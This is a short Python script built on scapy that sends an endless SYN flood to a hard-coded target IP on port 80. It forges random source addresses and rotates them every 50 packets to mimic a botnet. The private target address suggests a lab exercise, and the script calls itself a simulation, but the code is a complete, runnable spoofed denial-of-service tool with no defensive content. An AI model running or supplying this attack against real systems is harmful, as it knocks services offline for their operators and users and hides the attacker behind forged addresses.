import sys
import random
import time
from scapy.all import send, IP, TCP

TARGET_IP = "192.168.137.95" # <--- VERIFY IP
TARGET_PORT = 80

print(f"--- STARTING REALISTIC SPOOFED DoS (BOTNET SIMULATION) ---")
print("Strategy: Simulating 'Bots' that attack for short bursts.")
print("Press Ctrl+C to stop...")

try:
    packet_count = 0
    
    # Bot settings
    PACKETS_PER_BOT = 50  # Each IP sends 50 packets before we switch
    
    # Initialize first "Bot"
    current_fake_ip = f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
    current_sport = random.randint(1024, 65535)
    packets_sent_by_bot = 0

    while True:
        # Create packet from the current "Bot"
        pkt = IP(src=current_fake_ip, dst=TARGET_IP) / TCP(sport=current_sport, dport=TARGET_PORT, flags="S")
        
        send(pkt, verbose=False)
        
        packet_count += 1
        packets_sent_by_bot += 1
        
        # LOGIC: Switch "Bot" (IP) after a burst
        if packets_sent_by_bot >= PACKETS_PER_BOT:
            # Generate new random Bot Identity
            current_fake_ip = f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
            current_sport = random.randint(1024, 65535)
            packets_sent_by_bot = 0
            # No sleep here - Botnets switch instantly
            
        if packet_count % 50 == 0:
            print(f"Sent {packet_count} packets (Current Bot: {current_fake_ip})...", end="\r")

except KeyboardInterrupt:
    print("\nDDoS Simulation Stopped.")